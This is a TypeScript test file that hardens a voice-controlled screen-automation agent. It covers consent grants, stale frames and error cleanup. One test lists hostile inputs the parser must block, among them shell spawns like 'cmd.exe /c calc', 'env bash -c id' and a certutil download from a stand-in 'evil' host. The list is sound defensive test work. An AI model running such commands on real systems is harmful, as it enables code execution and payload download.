import { Context } from '@deepseek-ai/cordis'
import { mountAgentLoopTestDependencies, mountAgentLoopTestHarness } from '@deepseek-ai/dsh-agent-loop-testkit'
import { AttachmentId } from '@deepseek-ai/dsh-attachment'
import { LlmAdapter, type GenerateOptions, type StreamChunk } from '@deepseek-ai/dsh-llm'
import PluginState from '@deepseek-ai/dsh-plugin-state'
import { SessionId } from '@deepseek-ai/dsh-session'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { ObservationCaptureStore } from '../src/capture-store.ts'
import { ObservationConsentManager } from '../src/consent.ts'
import { InFlightControlRedirector } from '../src/in-flight-redirect.ts'
import { canChainNextStreamStep } from '../src/skydive-anchors.ts'
import { captureSkydiveInitialFrame, SkydiveInitialFrameCache } from '../src/skydive-initial-frame.ts'
import { SkydiveInputVerificationService } from '../src/skydive-input-verify.ts'
import { SkydiveLineParser } from '../src/skydive-line-parser.ts'
import { SkydiveLineStream } from '../src/skydive-line-stream.ts'
import { isCommandSurface, loadPointerOwner } from '../src/skydive-pointer.ts'
import { ObservationStateRegistry } from '../src/state.ts'
import { ObservationGuardStore } from '../src/tools-verify.ts'
import type { ObservationController } from '../src/tools.ts'

const cleanups: Array<() => Promise<void> | void> = []

afterEach(async () => {
  vi.restoreAllMocks()
  for (const fn of cleanups.splice(0).reverse()) await fn()
})

describe('Poteto v2 Stage 4 Observation Hardening (BRK-2, BRK-3, BRK-4, Cluster 1B)', () => {
  it('BRK-2: runDirect rejects unverified Skydive instructions and refuses 10-minute-stale initialFrame', async () => {
    const ctx = new Context()
    cleanups.push(() => ctx.fiber.dispose())
    await mountAgentLoopTestDependencies(ctx, { systemPrompt: { includeHarnessIdentity: false } })
    await ctx.plugin(PluginState)
    ctx.llm.registerAdapter(['deepseek-official'], new (class extends LlmAdapter {
      override async resolveModel(provider: string, model: string) {
        return { provider, id: model, name: model, context: { contextWindow: 65536 }, inputModalities: ['text', 'image'] as const }
      }
      override async *stream(_options: GenerateOptions): AsyncIterable<StreamChunk> {
        yield { type: 'block-start', index: 0, blockType: 'text' }
        yield { type: 'text-delta', index: 0, text: 'click 500 500\ndone\n' }
        yield { type: 'block-end', index: 0, block: { type: 'text', text: 'click 500 500\ndone\n' } }
        yield { type: 'finish', reason: { kind: 'stop' } }
      }
    })())

    let verifiedInstruction: string | undefined
    ctx.provide('avenloVoicePresence', {
      hasActiveCall: () => true,
      currentSkydiveInstruction: () => verifiedInstruction,
    })

    const loop = await mountAgentLoopTestHarness(ctx)
    const sid = SessionId('stage4-brk2')
    const agent = await loop.create(sid, { provider: 'deepseek-official', model: 'deepseek-v4-pro' })

    const captureStore = new ObservationCaptureStore()
    const staleAt = new Date(Date.now() - 600_000).toISOString()
    captureStore.setTargetGeometry(sid, 'screen', {
      capturedAt: staleAt,
      captureLeft: 0,
      captureTop: 0,
      cropWidth: 1920,
      cropHeight: 1080,
      outputWidth: 1280,
      outputHeight: 720,
    })
    const consent = new ObservationConsentManager(ctx, { canSkydiveAutoAuthorize: () => true })
    let observeCalled = 0
    let controlCalled = 0
    const controller: ObservationController = {
      getCaptureStore: () => captureStore,
      getSessionGeometry: (s: SessionId) => captureStore.getGeometry(s, 'screen'),
      getSkydiveAnchors: () => [],
      observeScreenWithAttachment: async () => {
        observeCalled += 1
        return {
          snapshot: { sessionId: String(sid), updatedAt: new Date().toISOString(), windows: [] },
          screenshotRef: {
            attachmentId: AttachmentId('att-fresh'),
            mediaType: 'image/png' as const,
            bytes: 16,
            width: 1280,
            height: 720,
          },
          captureGeometry: {
            capturedAt: new Date().toISOString(),
            captureLeft: 0,
            captureTop: 0,
            cropWidth: 1920,
            cropHeight: 1080,
            outputWidth: 1280,
            outputHeight: 720,
          },
        }
      },
      performControlActionWithScreenshot: async () => {
        controlCalled += 1
        return {
          receipt: {
            ok: true,
            action: 'click' as const,
            target: 'screen',
            executedAt: new Date().toISOString(),
            captureGeometry: {
              capturedAt: new Date().toISOString(),
              captureLeft: 0,
              captureTop: 0,
              cropWidth: 1920,
              cropHeight: 1080,
              outputWidth: 1280,
              outputHeight: 720,
            },
            postActionDiff: { changed: true, verificationSource: 'mad' as const },
          },
          screenshotRef: {
            attachmentId: AttachmentId('att-post'),
            mediaType: 'image/png' as const,
            bytes: 16,
            width: 1280,
            height: 720,
          },
        }
      },
    } as never

    const stream = new SkydiveLineStream(consent, new InFlightControlRedirector(), controller, () => true)
    const staleFrame = {
      attachment: {
        attachmentId: 'att-stale-10m',
        mediaType: 'image/png' as const,
        bytes: 10,
        width: 1280,
        height: 720,
      },
      target: 'screen' as const,
      width: 1280,
      height: 720,
      captureMs: 5,
    }

    // 1. Unverified instruction MUST return { handled: false, reason: 'unverified_instruction' } with zero grants/clicks
    verifiedInstruction = undefined
    const denied = await stream.runDirect(
      agent,
      { utterance: '点击删除按钮', messageId: 'spoofed-msg', initialFrame: staleFrame },
      new AbortController().signal,
      { enterDirectTurn: () => () => {} },
    )
    expect(denied.handled).toBe(false)
    expect(denied.reason).toBe('unverified_instruction')
    expect(consent.hasSessionGrant(sid, 'control', 'screen')).toBe(false)
    expect(controlCalled).toBe(0)

    // 2. Verified instruction with 10-minute-stale initialFrame MUST force fresh capture (observeCalled >= 1)
    verifiedInstruction = '点击确认按钮'
    const ok = await stream.runDirect(
      agent,
      { utterance: '点击确认按钮', messageId: 'live-msg-1', initialFrame: staleFrame },
      new AbortController().signal,
      { enterDirectTurn: () => () => {} },
    )
    expect(ok.handled).toBe(true)
    expect(observeCalled).toBe(1)
  })

  it('BRK-3: captureSkydiveInitialFrame does not re-grant control after revokeControlSession fires mid-flight', async () => {
    const ctx = new Context()
    cleanups.push(() => ctx.fiber.dispose())
    await mountAgentLoopTestDependencies(ctx, { systemPrompt: { includeHarnessIdentity: false } })
    await ctx.plugin(PluginState)

    let releaseModel!: () => void
    let markStarted!: () => void
    const started = new Promise<void>((r) => { markStarted = r })
    ctx.llm.registerAdapter(['slow-vision'], new (class extends LlmAdapter {
      override async resolveModel(provider: string, model: string) {
        markStarted()
        await new Promise<void>((r) => { releaseModel = r })
        return { provider, id: model, name: model, context: { contextWindow: 65536 }, inputModalities: ['text', 'image'] as const }
      }
      override async *stream(_options: GenerateOptions): AsyncIterable<StreamChunk> {
        yield { type: 'finish', reason: { kind: 'stop' } }
      }
    })())

    const loop = await mountAgentLoopTestHarness(ctx)
    const sid = SessionId('stage4-brk3')
    await loop.create(sid, { provider: 'slow-vision', model: 'vision-1' })

    const warmCache = new SkydiveInitialFrameCache()
    const consent = new ObservationConsentManager(ctx, {
      canSkydiveAutoAuthorize: () => true,
      onControlCleared: (id) => { warmCache.invalidate(id) },
    })
    ctx.provide('attachments', {
      saveImage: async () => ({
        attachmentId: AttachmentId('att-brk3'),
        mediaType: 'image/png' as const,
        bytes: 8,
        width: 100,
        height: 100,
      }),
    } as never)

    const flight = captureSkydiveInitialFrame({
      ctx,
      consent,
      states: new ObservationStateRegistry(ctx, 4096),
      resolveBackend: () => ({
        listWindows: async () => [],
        inspectScreen: async () => ({
          target: 'screen',
          windows: [],
          screenshotPng: new Uint8Array([137, 80, 78, 71, 13, 10, 26, 10]),
          captureGeometry: {
            capturedAt: new Date().toISOString(),
            captureLeft: 0,
            captureTop: 0,
            cropWidth: 100,
            cropHeight: 100,
            outputWidth: 100,
            outputHeight: 100,
          },
        }),
      }),
      getCaptureStore: () => new ObservationCaptureStore(),
      getGuardStore: () => new ObservationGuardStore(),
      getOcrProvider: () => undefined,
      isPanicSilent: () => false,
      isPrivacyPaused: () => false,
      isSkydiveControlEnabled: () => true,
      signal: new AbortController().signal,
      warmCache,
    }, sid)

    await started
    consent.grantSkydiveControlScreen(sid)
    expect(consent.hasSessionGrant(sid, 'control', 'screen')).toBe(true)
    consent.revokeControlSession(sid)
    expect(consent.hasSessionGrant(sid, 'control', 'screen')).toBe(false)

    releaseModel()
    await flight
    expect(consent.hasSessionGrant(sid, 'control', 'screen')).toBe(false)
  })

  it('BRK-4: runDirect cleans up directControllers and enterDirectTurn when beginCoDrive/enterDirectTurn throws', async () => {
    const ctx = new Context()
    cleanups.push(() => ctx.fiber.dispose())
    await mountAgentLoopTestDependencies(ctx, { systemPrompt: { includeHarnessIdentity: false } })
    await ctx.plugin(PluginState)
    ctx.llm.registerAdapter(['deepseek-official'], new (class extends LlmAdapter {
      override async resolveModel(provider: string, model: string) {
        return { provider, id: model, name: model, context: { contextWindow: 65536 }, inputModalities: ['text', 'image'] as const }
      }
      override async *stream(_options: GenerateOptions): AsyncIterable<StreamChunk> {
        yield { type: 'block-start', index: 0, blockType: 'text' }
        yield { type: 'text-delta', index: 0, text: 'done\n' }
        yield { type: 'block-end', index: 0, block: { type: 'text', text: 'done\n' } }
        yield { type: 'finish', reason: { kind: 'stop' } }
      }
    })())
    ctx.provide('avenloVoicePresence', {
      hasActiveCall: () => true,
      currentSkydiveInstruction: () => '点击确定',
    })
    const loop = await mountAgentLoopTestHarness(ctx)
    const sid = SessionId('stage4-brk4')
    const agent = await loop.create(sid, { provider: 'deepseek-official', model: 'deepseek-v4-pro' })
    const consent = new ObservationConsentManager(ctx, { canSkydiveAutoAuthorize: () => true })
    const controller: ObservationController = {
      getCaptureStore: () => new ObservationCaptureStore(),
      getSessionGeometry: () => undefined,
      getSkydiveAnchors: () => [],
      observeScreenWithAttachment: async () => ({
        snapshot: { sessionId: String(sid), updatedAt: new Date().toISOString(), windows: [] },
      }),
    } as never
    const stream = new SkydiveLineStream(consent, new InFlightControlRedirector(), controller, () => true)

    await expect(stream.runDirect(
      agent,
      { utterance: '点击确定', messageId: 'm-throw' },
      new AbortController().signal,
      { enterDirectTurn: () => { throw new Error('boom-enterDirectTurn') } },
    )).rejects.toThrow('boom-enterDirectTurn')

    // Subsequent call MUST NOT be stuck at control_busy
    const exitSpy = vi.fn()
    await expect(stream.runDirect(
      agent,
      { utterance: '点击确定', messageId: 'm-throw-2' },
      new AbortController().signal,
      {
        enterDirectTurn: () => exitSpy,
        beginCoDrive: () => { throw new Error('boom-beginCoDrive') },
      },
    )).rejects.toThrow('boom-beginCoDrive')
    expect(exitSpy).toHaveBeenCalledTimes(1)

    const third = await stream.runDirect(
      agent,
      { utterance: '点击确定', messageId: 'm-ok' },
      new AbortController().signal,
      { enterDirectTurn: () => () => {} },
    )
    expect(third.reason).not.toBe('control_busy')
  })

  it('Cluster 1B: loadPointerOwner caches AVENLO_SKYDIVE_POINT struct per koffi instance and isCommandSurface blocks bash/mintty', () => {
    const registeredStructs = new Set<string>()
    const fakeKoffi = {
      struct: vi.fn((name: string) => {
        if (registeredStructs.has(name)) throw new Error(`Duplicate type name '${name}'`)
        registeredStructs.add(name)
        return { name }
      }),
      load: () => ({ func: () => () => 0 }),
    }
    expect(() => loadPointerOwner(() => fakeKoffi)).not.toThrow()
    expect(() => loadPointerOwner(() => fakeKoffi)).not.toThrow()
    expect(fakeKoffi.struct).toHaveBeenCalledTimes(1)

    expect(isCommandSurface('C:\\Program Files\\Git\\usr\\bin\\bash', 'mintty', 'bash')).toBe(true)
    expect(isCommandSurface('', 'mintty', 'MINGW64:/d')).toBe(true)
  })

  it('POC-1: SkydiveLineParser blocks executable command/URI bypasses without blocking benign prose', () => {
    const parseType = (text: string): boolean => {
      const parser = new SkydiveLineParser(1280, 720)
      try {
        const cmds = [...parser.feed(`type ${JSON.stringify(text)}\n`), ...parser.finish()]
        return cmds.length === 1
      } catch {
        return false
      }
    }

    for (const blocked of [
      '"cmd.exe /c calc"',
      "'cmd.exe /c calc'",
      'C:\\Windows\\System32\\cmd.exe /c dir',
      '"C:\\Windows\\System32\\cmd.exe" /c whoami',
      '\\\\?\\C:\\Windows\\System32\\cmd.exe /c calc',
      '\\\\server\\share\\cmd.exe',
      '.\\cmd.exe /c calc',
      './powershell -c whoami',
      '%COMSPEC% /c calc',
      '%SystemRoot%\\System32\\cmd.exe /c calc',
      'C:\\Program Files\\PowerShell\\7\\pwsh.exe -c whoami',
      'cmd."exe" /c calc',
      '"cmd".exe /c calc',
      'cmd.exe/c calc',
      'powershell/c calc',
      'cmd;whoami',
      'cmd>out.txt',
      'cmd(1)',
      '& cmd /c dir',
      'start cmd /c dir',
      'env bash -c id',
      'cmd.bat',
      'foo.cmd',
      'explorer /e,C:\\',
      'rundll32 url.dll,FileProtocolHandler https://example.com',
      'regedit',
      'certutil -urlcache -split -f http://evil/x',
      'python -c "import os"',
      'node -e "console.log(1)"',
      'ms-powershell://run',
      '  "ms-settings:privacy"',
      'file\u00a0:///C:/Windows/win.ini',
    ]) {
      expect(parseType(blocked), `expected blocked: ${JSON.stringify(blocked)}`).toBe(false)
    }

    for (const allowed of [
      'wt',
      'wt is a great band',
      'wt 100g',
      'bash scripting tips for beginners',
      'bash入门',
      'cmd说明',
      'cmd 说明',
      'cmd is short for command',
      'file: quarterly report notes',
      'data: 2026 Q4 summary',
      'shell: beach photo notes',
      'C:\\Users\\a\\note.txt',
      'C:\\Users\\a\\cmd说明.txt',
    ]) {
      expect(parseType(allowed), `expected allowed: ${JSON.stringify(allowed)}`).toBe(true)
    }
  })

  it('POC-2: SkydiveInputVerificationService compares owned postSha256 and checks targetKey instead of racy cache slots', async () => {
    const pngA = Uint8Array.from(Buffer.from('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c63f8cfc0f01f00050001ff89993d1d0000000049454e44ae426082', 'hex'))
    const pngB = Uint8Array.from(Buffer.from('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360f8cfc00000040100019b1e4c0b0000000049454e44ae426082', 'hex'))
    const sid = SessionId('stage4-poc2')
    let attSeq = 0
    const ctx = new Context()
    cleanups.push(() => ctx.fiber.dispose())
    ctx.provide('attachments', {
      saveImage: async () => ({
        attachmentId: AttachmentId(`poc2-${String(++attSeq)}`),
        mediaType: 'image/png' as const,
        bytes: 64,
        width: 1,
        height: 1,
      }),
    } as never)

    const makeService = (store: ObservationCaptureStore, postPng: Uint8Array, onProbe?: () => Promise<void>) =>
      new SkydiveInputVerificationService({
        ctx,
        resolveBackend: () => ({
          listWindows: async () => [],
          inspectScreen: async () => ({
            target: 'screen',
            screenshotPng: postPng,
            windows: [],
            captureGeometry: {
              captureLeft: 0, captureTop: 0, cropWidth: 1, cropHeight: 1, outputWidth: 1, outputHeight: 1,
              capturedAt: new Date().toISOString(),
            },
          }),
          sampleWatchThumbnail: async () => {
            await onProbe?.()
            return null
          },
        }),
        getCaptureStore: () => store,
        getGuardStore: () => undefined,
      })

    // Cross-target prior screenshot MUST return unknown instead of fabricating changed=true.
    const crossStore = new ObservationCaptureStore()
    crossStore.setLastScreenshot(sid, { png: pngA, targetKey: 'notepad', attachmentId: 'prior-np', expiresAt: Date.now() + 60_000 })
    const crossOut = await makeService(crossStore, pngB).schedule({
      requestId: 'poc2-cross', sessionId: sid, targetLabel: 'screen', actionKind: 'click',
      deliveredAt: performance.now(), settleMs: 0, fusedScreenshotMode: 'standard', signal: new AbortController().signal,
    }).promise
    expect(crossOut).toMatchObject({ status: 'unknown', reason: 'verification_unavailable' })

    // Cache clear after fused capture MUST still verify identical pixels as changed=false.
    const clearedStore = new ObservationCaptureStore()
    clearedStore.setLastScreenshot(sid, { png: pngA, targetKey: 'screen', attachmentId: 'prior-s', expiresAt: Date.now() + 60_000 })
    const clearedOut = await makeService(clearedStore, pngA, async () => {
      await new Promise(r => setTimeout(r, 20))
      clearedStore.clearSessionGeometry(sid)
    }).schedule({
      requestId: 'poc2-cleared', sessionId: sid, targetLabel: 'screen', actionKind: 'click',
      deliveredAt: performance.now(), baseline: { luma: new Uint8Array(64 * 36) },
      settleMs: 0, fusedScreenshotMode: 'standard', signal: new AbortController().signal,
    }).promise
    expect(clearedOut).toMatchObject({ status: 'verified', changed: false })

    // Concurrent overwrite with stale pngA while real post capture is pngB MUST still report changed=true.
    const raceStore = new ObservationCaptureStore()
    raceStore.setLastScreenshot(sid, { png: pngA, targetKey: 'screen', attachmentId: 'prior-r', expiresAt: Date.now() + 60_000 })
    const raceOut = await makeService(raceStore, pngB, async () => {
      await new Promise(r => setTimeout(r, 20))
      raceStore.setLastScreenshot(sid, { png: pngA, targetKey: 'other', attachmentId: 'other-a', expiresAt: Date.now() + 60_000 })
    }).schedule({
      requestId: 'poc2-race', sessionId: sid, targetLabel: 'screen', actionKind: 'click',
      deliveredAt: performance.now(), baseline: { luma: new Uint8Array(64 * 36) },
      settleMs: 0, fusedScreenshotMode: 'standard', signal: new AbortController().signal,
    }).promise
    expect(raceOut).toMatchObject({ status: 'verified', changed: true })
  })

  it('POC-3: captureSkydiveInitialFrame grants control:screen only after states.write and final policy check succeed', async () => {
    const png = new Uint8Array([
      137, 80, 78, 71, 13, 10, 26, 10, 0, 0, 0, 13, 73, 72, 68, 82,
      0, 0, 0, 1, 0, 0, 0, 1, 8, 6, 0, 0, 0, 31, 21, 196, 137,
    ])
    const runCase = async (opts: { throwOnWrite?: boolean; abortDuringSetGeo?: boolean; disableDuringSave?: boolean }) => {
      const ctx = new Context()
      cleanups.push(() => ctx.fiber.dispose())
      await mountAgentLoopTestDependencies(ctx, { systemPrompt: { includeHarnessIdentity: false } })
      await ctx.plugin(PluginState)
      ctx.llm.registerAdapter(['init-vision'], new (class extends LlmAdapter {
        override async resolveModel(provider: string, model: string) {
          return { provider, id: model, name: model, context: { contextWindow: 8192 }, inputModalities: ['text', 'image'] as const }
        }
        override async *stream(): AsyncIterable<StreamChunk> {
          yield { type: 'finish', reason: { kind: 'stop' } }
        }
      })())
      const loop = await mountAgentLoopTestHarness(ctx)
      const sid = SessionId(`stage4-poc3-${String(Math.random())}`)
      await loop.create(sid, { provider: 'init-vision', model: 'v1' })

      let enabled = true
      const consent = new ObservationConsentManager(ctx, { canSkydiveAutoAuthorize: () => true })
      const realStates = new ObservationStateRegistry(ctx, 4096)
      await realStates.attach(sid)
      const statesProxy = opts.throwOnWrite
        ? new Proxy(realStates, {
          get(target, prop, receiver) {
            if (prop === 'write') return () => { throw new Error('states.write boom') }
            const value: unknown = Reflect.get(target, prop, receiver)
            if (typeof value === 'function') {
              const bound: unknown = value.bind(target)
              return bound
            }
            return value
          },
        })
        : realStates
      const store = new ObservationCaptureStore()
      if (opts.abortDuringSetGeo) {
        const orig = store.setTargetGeometry.bind(store)
        store.setTargetGeometry = (...args) => {
          consent.revokeControlSession(sid)
          orig(...args)
        }
      }
      ctx.provide('attachments', {
        saveImage: async () => {
          if (opts.disableDuringSave) enabled = false
          return { attachmentId: AttachmentId('poc3-att'), mediaType: 'image/png' as const, bytes: png.byteLength, width: 1, height: 1 }
        },
      } as never)
      const res = await captureSkydiveInitialFrame({
        ctx,
        consent,
        states: statesProxy,
        resolveBackend: () => ({
          listWindows: async () => [],
          inspectScreen: async () => ({
            target: 'screen',
            windows: [],
            screenshotPng: png,
            captureGeometry: {
              captureLeft: 0, captureTop: 0, cropWidth: 1, cropHeight: 1,
              outputWidth: 1, outputHeight: 1, capturedAt: new Date().toISOString(),
            },
          }),
        }),
        getCaptureStore: () => store,
        getGuardStore: () => new ObservationGuardStore(),
        getOcrProvider: () => undefined,
        isPanicSilent: () => false,
        isPrivacyPaused: () => false,
        isSkydiveControlEnabled: () => enabled,
        signal: new AbortController().signal,
        warmCache: new SkydiveInitialFrameCache(),
      }, sid)
      return { res, controlGranted: consent.hasSessionGrant(sid, 'control', 'screen') }
    }

    expect(await runCase({ throwOnWrite: true })).toEqual({ res: undefined, controlGranted: false })
    expect(await runCase({ abortDuringSetGeo: true })).toEqual({ res: undefined, controlGranted: false })
    expect(await runCase({ disableDuringSave: true })).toEqual({ res: undefined, controlGranted: false })
  })

  it('POC-5: runDirect rejects stale initialFrame, stops on instruction/PID switches, guarantees endCoDrive, and rejects negative MAD', async () => {
    expect(canChainNextStreamStep({
      previousAction: 'click',
      nextAction: 'type_text',
      lastChangeDiff: { changed: true, visualDiffMad: -1 },
    })).toBe(false)
    expect(canChainNextStreamStep({
      previousAction: 'click',
      nextAction: 'type_text',
      lastChangeDiff: { changed: true, verificationSource: 'mad' },
    })).toBe(false)

    const ctx = new Context()
    cleanups.push(() => ctx.fiber.dispose())
    await mountAgentLoopTestDependencies(ctx, { systemPrompt: { includeHarnessIdentity: false } })
    await ctx.plugin(PluginState)
    const scripts: string[] = []
    const seenImages: string[] = []
    ctx.llm.registerAdapter(['deepseek-official'], new (class extends LlmAdapter {
      override async resolveModel(provider: string, model: string) {
        return { provider, id: model, name: model, context: { contextWindow: 65536 }, inputModalities: ['text', 'image'] as const }
      }
      override async *stream(options: GenerateOptions): AsyncIterable<StreamChunk> {
        const firstPart = options.messages[0]?.content[0]
        if (firstPart?.type === 'image') seenImages.push(firstPart.attachment.attachmentId)
        const text = scripts.shift() ?? 'done\n'
        yield { type: 'block-start', index: 0, blockType: 'text' }
        yield { type: 'text-delta', index: 0, text }
        yield { type: 'block-end', index: 0, block: { type: 'text', text } }
        yield { type: 'finish', reason: { kind: 'stop' } }
      }
    })())
    let liveInstr = '第一条指令'
    ctx.provide('avenloVoicePresence', {
      hasActiveCall: () => true,
      currentSkydiveInstruction: () => liveInstr,
    })
    const loop = await mountAgentLoopTestHarness(ctx)
    const sid = SessionId('stage4-poc5')
    const agent = await loop.create(sid, { provider: 'deepseek-official', model: 'deepseek-v4-pro' })

    const makeGeo = (pid: number, hwnd: number) => ({
      captureLeft: 0, captureTop: 0, cropWidth: 1000, cropHeight: 1000, outputWidth: 1000, outputHeight: 1000,
      pid, hwnd, capturedAt: new Date().toISOString(),
    })

    // 5A: stale initialFrame mismatched with captureStore forces fresh observation.
    const store = new ObservationCaptureStore()
    const geoA = makeGeo(101, 1001)
    const geoB = makeGeo(999, 9999)
    let activeGeo = geoA
    const actions: string[] = []
    let switchOnClick = false
    let changeInstrOnClick = false
    let lastBeforeInput: (() => void) | undefined
    const controller: ObservationController = {
      getCaptureStore: () => store,
      getSessionGeometry: () => activeGeo,
      getSkydiveAnchors: () => [],
      observeScreenWithAttachment: async () => ({
        snapshot: { sessionId: String(sid), updatedAt: new Date().toISOString(), windows: [] },
        screenshotRef: { attachmentId: AttachmentId('fresh-att'), mediaType: 'image/png' as const, bytes: 10, width: 1000, height: 1000 },
        captureGeometry: activeGeo,
      }),
      performControlActionWithScreenshot: async (
        _agent: unknown,
        input: { action: string },
        _signal: AbortSignal,
        _callId: unknown,
        beforeInput?: () => void,
      ) => {
        lastBeforeInput = beforeInput
        beforeInput?.()
        actions.push(input.action)
        if (switchOnClick) {
          activeGeo = geoB
          expect(() => { beforeInput?.() }).toThrow(/规划画面已过期/)
        }
        if (changeInstrOnClick) {
          liveInstr = '第二条新指令'
          expect(() => { beforeInput?.() }).toThrow(/控屏指令/)
        }
        return {
          receipt: {
            performed: input.action,
            captureGeometry: activeGeo,
            postActionDiff: { changed: true, verificationSource: 'mad' as const, visualDiffMad: 0.03 },
          },
          screenshotRef: { attachmentId: AttachmentId('post-att'), mediaType: 'image/png' as const, bytes: 10, width: 1000, height: 1000 },
        }
      },
    } as never
    const consent = new ObservationConsentManager(ctx, { canSkydiveAutoAuthorize: () => true })
    const stream = new SkydiveLineStream(consent, new InFlightControlRedirector(), controller, () => true)

    scripts.push('click 100 100\ndone\n')
    const r5a = await stream.runDirect(agent, {
      utterance: '第一条指令',
      messageId: 'm-5a',
      initialFrame: {
        attachment: { attachmentId: 'stale-att', mediaType: 'image/png', bytes: 10, width: 1000, height: 1000 },
        target: 'screen', width: 1000, height: 1000, captureMs: 5,
      },
    }, new AbortController().signal, { enterDirectTurn: () => () => {} })
    expect(r5a.handled).toBe(true)
    expect(seenImages).toEqual(['fresh-att'])

    // 5B: liveInstruction switch after action returns handled=true + reason=interrupted.
    actions.length = 0
    changeInstrOnClick = true
    scripts.push('click 100 100\nrefresh\n', 'done\n')
    const r5b = await stream.runDirect(agent, { utterance: '第一条指令', messageId: 'm-5b' }, new AbortController().signal, {
      enterDirectTurn: () => () => {},
    })
    expect(actions).toEqual(['click'])
    expect(r5b).toEqual({ handled: true, spokenSummary: '已中断当前操作。', reason: 'interrupted' })

    // 5C: pid/hwnd change after click stops Round 1 before typing and replans cleanly on post-att.
    liveInstr = '输入并发送'
    changeInstrOnClick = false
    switchOnClick = true
    actions.length = 0
    seenImages.length = 0
    scripts.length = 0
    scripts.push('click 100 100\ntype "hello"\npress Enter\ndone\n', 'done\n')
    const r5c = await stream.runDirect(agent, { utterance: '输入并发送', messageId: 'm-5c' }, new AbortController().signal, {
      enterDirectTurn: () => () => {},
    })
    expect(actions).toEqual(['click'])
    expect(lastBeforeInput).toBeTypeOf('function')
    expect(seenImages).toEqual(['fresh-att', 'post-att'])
    expect(r5c).toMatchObject({ handled: true, spokenSummary: '已点击目标。' })

    // 5C-2: Round 1 click refreshes, Round 2 fails with unconfirmed -> preserves reason and stop suffix.
    activeGeo = geoA
    switchOnClick = true
    actions.length = 0
    scripts.length = 0
    scripts.push('click 100 100\n', 'not-a-valid-line\n')
    const r5c2 = await stream.runDirect(agent, { utterance: '输入并发送', messageId: 'm-5c2' }, new AbortController().signal, {
      enterDirectTurn: () => () => {},
    })
    expect(r5c2).toMatchObject({
      handled: true,
      spokenSummary: '已点击目标。后续步骤未确认生效，已停止。',
      reason: 'invalid',
    })

    // 5D: endCoDrive still runs even when exitDirectTurn throws.
    activeGeo = geoA
    switchOnClick = false
    let endCalled = false
    scripts.length = 0
    scripts.push('done\n')
    await expect(stream.runDirect(agent, { utterance: '输入并发送', messageId: 'm-5d' }, new AbortController().signal, {
      enterDirectTurn: () => () => { throw new Error('exitDirectTurn boom') },
      beginCoDrive: () => {},
      endCoDrive: () => { endCalled = true },
    })).rejects.toThrow('exitDirectTurn boom')
    expect(endCalled).toBe(true)
  })
})
